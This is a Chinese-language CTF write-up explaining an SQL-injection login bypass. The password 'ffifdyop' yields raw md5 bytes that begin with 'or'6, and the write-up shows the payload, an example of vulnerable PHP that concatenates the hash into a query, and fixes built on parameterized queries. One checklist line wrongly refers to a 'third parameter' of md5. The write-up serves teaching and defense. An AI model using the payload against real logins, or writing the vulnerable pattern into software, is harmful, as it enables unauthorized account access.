---
date: 2026-12-02 21:00:00
slug: php-ffifdyop-md5-login
categories:
  - PHP
  - Web
  - SQL注入
---

# 登录框写着“md5 加密很安全”——用 `ffifdyop` 拆掉它

> **题目类型**：`md5($pass, true)` 二进制输出导致的 SQL 注入
>
> **Flag**：`CTF2{49ab32f0-d1d7-41e5-9640-7a31c83274db}`

---

## 题目现象

**一个登录页面，只要 `password` 一个参数。源码里只有一句提示：**

```html
<!--        md5加密，很安全！-->
```

**这句话本身就是出题人的嘲讽。**md5 “安全”的前提是它只用来存哈希，**但如果这个哈希被直接拼进 SQL，就不安全了。**

---

## Payload

```text
password=ffifdyop
```

**直接登录成功，拿到 flag。**

---

## 原理

### 第一步：php 的 md5 有两个模式

```php
md5("ffifdyop")        // 276f722736c95d99e921722cf9ed621c   （十六进制字符串）
md5("ffifdyop", true)  // "'or'6\xc9]\x99\xe9!r,\xf9\xedb\x1c" （原始二进制）
```

**第二个参数 `true` 时，返回的是 16 字节的**原始二进制**，不是 32 位十六进制。**

### 第二步：这 16 字节里有 `'or'6`

```text
' o r ' 6 \xc9 ] \x99 ...
```

**前六个字节是 `'or'6`——刚好是一个能闭合引号的注入片段。**

### 第三步：拼进 SQL 长这样

**假设后端代码是：**

```php
$pass = md5($_POST['password'], true);
$sql  = "SELECT * FROM users WHERE password = '$pass'";
```

**代入 `ffifdyop` 后：**

```sql
SELECT * FROM users WHERE password = ''or'6\xc9]\x99...'
```

**拆开看：**

```sql
password = ''        ← 空字符串
or '6\xc9...'        ← 非零字符串，布尔为真
```

**`'' or 非零字符串` → 永真 → 查出第一条用户 → 登录成功。**

---

## 为什么偏偏是 ffifdyop

**不是随便一个字符串都行。**要同时满足：

```
① 它的 md5 原始二进制里，要出现 ' 或 " 来闭合引号
② 闭合之后还要凑出 or 和一个恒真表达式
```

**`ffifdyop` 是经过筛选出来的一个特例，**它的 md5 原始字节：

```text
27 6f 72 27 36 c9 5d 99 e9 21 72 2c f9 ed 62 1c
'  o  r  '  6  ...
```

**这是公开的、被反复使用的经典值，记住它就行。**

---

| 写法 | 返回值 | 能否注入 |
| --- | --- | --- |
| `md5($p)` | 32 位十六进制，只有 `0-9a-f` | 不含引号，**不能** |
| `md5($p, true)` | 16 字节原始二进制，可能含 `'`、`"` | **可能** |
| `password_hash()` | `$2y$10$...`，含 `$` `.` `/` | 需另找绕过 |

---

## 修复方式

**三层，任何一层做对都能挡住：**

```php
// ① 不要用 md5 存密码
$hash = password_hash($password, PASSWORD_DEFAULT);
password_verify($password, $hash);

// ② 必须用参数化查询，绝不拼字符串
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$username]);

// ③ 就算非用 md5，也别用 raw 模式
md5($password)   // false 或不传第二个参数，返回值只含十六进制字符
```

**根因不是 md5 弱，是“把哈希当可信数据拼进 SQL”。**参数化查询能挡住所有注入，**不管哈希长什么样。**

---

??? note "验证脚本"

    ```python
    import hashlib

    s = "ffifdyop"
    print("hex :", hashlib.md5(s.encode()).hexdigest())
    print("raw :", bytes.fromhex(hashlib.md5(s.encode()).hexdigest()))
    ```

    输出：

    ```text
    hex : 276f722736c95d99e921722cf9ed621c
    raw : b"'or'6\xc9]\x99\xe9!r,\xf9\xedb\x1c"
    ```

??? note "判断这类题的顺序"

    ```
    ① 看到 md5 + 登录框 + SQL     → 想 ffifdyop
    ② 看到 md5(..., true) 或在源码里看到第三个参数 → 基本确定
    ③ 不确定时直接试 password=ffifdyop，成本一条请求
    ④ 试了不对，再回头看是不是 0e 弱类型
    ```

    **一句总结：`md5()` 默认是安全的十六进制，`md5(..., true)` 给的是**任意字节**——任意字节能干的事，就包括 SQL 注入。**
